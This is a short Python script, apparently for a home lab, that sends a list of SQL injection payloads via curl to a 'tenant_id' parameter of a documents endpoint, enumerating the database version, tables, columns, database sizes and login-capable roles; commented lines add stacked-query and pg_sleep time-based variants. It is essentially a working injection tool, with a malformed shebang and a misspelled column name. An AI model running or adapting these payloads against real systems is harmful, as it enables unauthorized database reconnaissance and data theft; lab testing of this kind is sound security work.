#!/usr/bin env python3
import os


print(os.ctermid())
payloads = ["select * from dummy_table", "select version()", "select count(*) from dummy_table", "select tablename from pg_tables where schemaname='public'", "select column_name, data_type from information_schema.columns where table_name='documents'", "select dataname, pg_database_size(datname) from pg_database", "select rolname from pg_roles where rolcanlogin=true"]
for i in range(1):
    for payload in payloads:
        inject = "curl -G --data-urlencode \"tenant_id={}\" http://compute.home.lab:5000/documents".format(payload)
        os.system(inject)

# "curl -G --data-urlencode "tenant_id=select * from dummy_table" http://compute.home.lab:5000/documents"
# "curl -G --data-urlencode "tenant_id=SELECT version();" http://compute.home.lab:5000/documents"
# "curl -G --data-urlencode "tenant_id=AND pg_sleep(5)" http://compute.home.lab:5000/documents" ]


# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20version();"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20COUNT(*)%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20name,%20age%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20tablename%20FROM%20pg_tables%20WHERE%20schemaname='public';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20column_name,%20data_type%20FROM%20information_schema.columns%20WHERE%20table_name='documents';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_database_size(datname)%20FROM%20pg_database;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20rolname%20FROM%20pg_roles%20WHERE%20rolcanlogin=true;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20count(*)%20as%20active_connections%20FROM%20pg_stat_activity%20WHERE%20datname='docs';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_size_pretty(pg_database_size(datname))%20as%20size%20FROM%20pg_database;"
